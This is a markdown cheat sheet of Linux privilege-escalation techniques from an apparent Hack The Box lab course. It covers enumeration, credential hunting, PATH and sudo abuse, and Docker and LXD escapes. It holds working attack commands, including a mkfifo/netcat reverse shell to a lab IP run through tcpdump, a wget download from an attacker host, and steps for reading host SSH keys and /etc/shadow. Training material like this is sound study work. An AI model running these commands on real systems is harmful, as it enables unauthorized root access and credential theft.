---
title: 'Linux Privilege Escalation'
description: 'Credential hunting, PATH abuse, sudo rights abuse, Docker/LXD escapes, and system enumeration'
category: 'Linux'
pubDate: '2026-12-29'
---

## Spawning a Better Shell

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Fix the terminal after spawning:

```bash
export TERM=xterm
```

Full upgrade method — background the shell, set the local terminal raw, foreground it again, then reset:

```bash
# CTRL + Z to background
stty raw -echo
fg
# back in the shell:
reset
export TERM=xterm
```

See [this write-up](https://blog.ropnop.com/upgrading-simple-shells-to-fully-interactive-ttys/) for the full explanation.

## Environment Enumeration

Orient yourself first:

- `whoami` — what user are we?
- `id` — what groups does our user belong to?
- `hostname` — what is the server named?
- `ifconfig`/`ip a` — what subnet, any additional NICs?
- `sudo -l` — can we run anything as another user/root without a password?

```shell-session
L3bnn@htb[/htb]$ cat /etc/os-release
L3bnn@htb[/htb]$ echo $PATH
L3bnn@htb[/htb]$ env
L3bnn@htb[/htb]$ uname -a
L3bnn@htb[/htb]$ lscpu
L3bnn@htb[/htb]$ cat /etc/shells
```

Check for defenses in place: [Exec Shield](https://en.wikipedia.org/wiki/Exec_Shield), [iptables](https://linux.die.net/man/8/iptables), [AppArmor](https://apparmor.net/), [SELinux](https://www.redhat.com/en/topics/linux/what-is-selinux), [Fail2ban](https://github.com/fail2ban/fail2ban), [Snort](https://www.snort.org/faq/what-is-snort), [ufw](https://wiki.ubuntu.com/UncomplicatedFirewall).

### Users, Groups, and Hashes

```shell-session
L3bnn@htb[/htb]$ cat /etc/passwd
L3bnn@htb[/htb]$ cat /etc/passwd | cut -f1 -d:
L3bnn@htb[/htb]$ grep "sh$" /etc/passwd    # users with a login shell
L3bnn@htb[/htb]$ cat /etc/group
L3bnn@htb[/htb]$ getent group sudo
```

| Algorithm | Hash Prefix |
|---|---|
| Salted MD5 | `$1$`... |
| SHA-256 | `$5$`... |
| SHA-512 | `$6$`... |
| BCrypt | `$2a$`... |
| Scrypt | `$7$`... |
| Argon2 | `$argon2i$`... |

### Filesystem

```shell-session
L3bnn@htb[/htb]$ ls /home
L3bnn@htb[/htb]$ df -h                                              # mounted filesystems
L3bnn@htb[/htb]$ cat /etc/fstab | grep -v "#" | column -t            # unmounted filesystems
L3bnn@htb[/htb]$ find / -type f -name ".*" -exec ls -l {} \; 2>/dev/null   # hidden files
L3bnn@htb[/htb]$ find / -type d -name ".*" -ls 2>/dev/null                 # hidden directories
L3bnn@htb[/htb]$ ls -l /tmp /var/tmp /dev/shm                               # temp files
```

### Processes, History, and Packages

```shell-session
L3bnn@htb[/htb]$ history
L3bnn@htb[/htb]$ find / -type f \( -name *_hist -o -name *_history \) -exec ls -l {} \; 2>/dev/null
L3bnn@htb[/htb]$ ls -la /etc/cron.daily/
L3bnn@htb[/htb]$ find /proc -name cmdline -exec cat {} \; 2>/dev/null | tr " " "\n"
L3bnn@htb[/htb]$ apt list --installed | tr "/" " " | cut -d" " -f1,3 | sed 's/[0-9]://g'
L3bnn@htb[/htb]$ sudo -V
L3bnn@htb[/htb]$ ls -l /bin /usr/bin/ /usr/sbin/
L3bnn@htb[/htb]$ ps aux | grep root
```

[GTFObins](https://gtfobins.github.io) lists binaries that can potentially be abused to escalate privileges — worth diffing against the host's installed binaries.

```shell-session
L3bnn@htb[/htb]$ strace ping -c1 10.129.112.20                       # trace system calls
L3bnn@htb[/htb]$ find / -type f \( -name *.conf -o -name *.config \) -exec ls -l {} \; 2>/dev/null
L3bnn@htb[/htb]$ find / -type f -name "*.sh" 2>/dev/null | grep -v "src\|snap\|share"
```

## Linux Services & Internals Enumeration

```shell-session
L3bnn@htb[/htb]$ ip a                       # interfaces
L3bnn@htb[/htb]$ cat /etc/hosts             # anything interesting?
L3bnn@htb[/htb]$ lastlog                    # last login per user
L3bnn@htb[/htb]$ w                          # currently logged-in users
```

Finding history files directly:

```shell-session
L3bnn@htb[/htb]$ find / -type f \( -name *_hist -o -name *_history \) -exec ls -l {} \; 2>/dev/null
```

## Credential Hunting

Credentials turn up in configuration files (`.conf`, `.config`, `.xml`), shell scripts, bash history, backup (`.bak`) files, database files, or plain text files. `/var` typically holds the web root, which may leak database credentials — a common case being MySQL credentials in a WordPress config:

```shell-session
htb_student@NIX02:~$ grep 'DB_USER\|DB_PASSWORD' wp-config.php

define( 'DB_USER', 'wordpressuser' );
define( 'DB_PASSWORD', 'WPadmin123!' );
```

```shell-session
htb_student@NIX02:~$ find / ! -path "*/proc/*" -iname "*config*" -type f 2>/dev/null
```

The spool/mail directories, if accessible, may also contain valuable information.

### SSH Keys

Search for accessible private keys — a more privileged user's key, or one reused on other hosts. Always check `known_hosts` for lateral movement targets.

```shell-session
htb_student@NIX02:~$ ls ~/.ssh

id_rsa  id_rsa.pub  known_hosts
```

## PATH Abuse

[`PATH`](http://www.linfo.org/path_env_var.html) specifies directories where an executable can be found without an absolute path. Check it with `env | grep PATH` or `echo $PATH`.

Creating a script/program in a PATH directory makes it runnable from any directory:

```shell-session
htb_student@NIX02:~$ pwd && conncheck

/usr/local/sbin
<netstat-like output>
```

The `conncheck` script created in `/usr/local/sbin` will run from anywhere since that directory is on PATH.

Adding `.` to PATH adds the *current working directory* to the search list — dangerous, since a malicious script can then shadow a common binary:

```shell-session
htb_student@NIX02:~$ PATH=.:${PATH}
htb_student@NIX02:~$ export PATH
```

```shell-session
htb_student@NIX02:~$ touch ls
htb_student@NIX02:~$ echo 'echo "PATH ABUSE!!"' > ls
htb_student@NIX02:~$ chmod +x ls
htb_student@NIX02:~$ ls

PATH ABUSE!!
```

## Sudo Rights Abuse

`sudo` privileges let an account run certain commands in the context of root (or another account) without switching users. Checked with `sudo -l` — entries with `NOPASSWD` are visible without a password.

```shell-session
htb_student@NIX02:~$ sudo -l

User sysadm may run the following commands on NIX02:
    (root) NOPASSWD: /usr/sbin/tcpdump
```

A command granted too loosely can be abused in unintended ways. `tcpdump`'s `-z postrotate-command` option, for example, runs an arbitrary file after each savefile rotation:

```shell-session
htb_student@NIX02:~$ cat /tmp/.test

rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.3 443 >/tmp/f
```

```shell-session
htb_student@NIX02:~$ sudo /usr/sbin/tcpdump -ln -i ens192 -w /dev/null -W 1 -G 1 -z /tmp/.test -Z root
```

A listener on the attack box then catches a root shell almost instantly:

```shell-session
L3bnn@htb[/htb]$ nc -lnvp 443

root@NIX02:~# id && hostname
uid=0(root) gid=0(root) groups=0(root)
```

## Docker Privilege Escalation

### Shared Directories (Volume Mounts)

```bash
# Inside container - look for mounted host directories
ls -la /
cd /hostsystem/home/<user>
cat /hostsystem/home/<user>/.ssh/id_rsa

# Use the stolen SSH key
ssh <user>@<host-ip> -i stolen.key
```

### Docker Socket Exploitation

```bash
# Check for the socket
ls -al /app/docker.sock
ls -al /var/run/docker.sock

# Download the docker binary if missing
wget https://<attacker-ip>/docker -O docker
chmod +x docker

# Enumerate containers
./docker -H unix:///app/docker.sock ps

# Create a privileged container with the host root mounted
./docker -H unix:///app/docker.sock run --rm -d --privileged -v /:/hostsystem <image-name>

# Access the new container
./docker -H unix:///app/docker.sock exec -it <container-id> /bin/bash
cat /hostsystem/root/.ssh/id_rsa
```

## LXC / LXD Privilege Escalation

```shell-session
devops@NIX02:~$ id

uid=1009(devops) gid=1009(devops) groups=1009(devops),110(lxd)
```

```shell-session
devops@NIX02:~$ unzip alpine.zip
devops@NIX02:~$ lxd init
# accept the defaults for each prompt
```

Import the local image:

```shell-session
devops@NIX02:~$ lxc image import alpine.tar.gz alpine.tar.gz.root --alias alpine
```

Start a **privileged** container (`security.privileged=true`) so there's no UID mapping — root in the container is root on the host:

```shell-session
devops@NIX02:~$ lxc init alpine r00t -c security.privileged=true
```

Mount the host filesystem into it:

```shell-session
devops@NIX02:~$ lxc config device add r00t mydev disk source=/ path=/mnt/root recursive=true
```

Spawn a shell inside and browse the host filesystem as root — e.g. `/mnt/root/root` for `/etc/shadow`, SSH keys, etc.:

```shell-session
devops@NIX02:~$ lxc start r00t
devops@NIX02:~/64-bit Alpine$ lxc exec r00t /bin/sh

~ # id
uid=0(root) gid=0(root)
```

## Tools

- [linpeas](https://github.com/peass-ng/PEASS-ng/tree/master/linPEAS)
- [LinEnum](https://github.com/rebootuser/LinEnum)
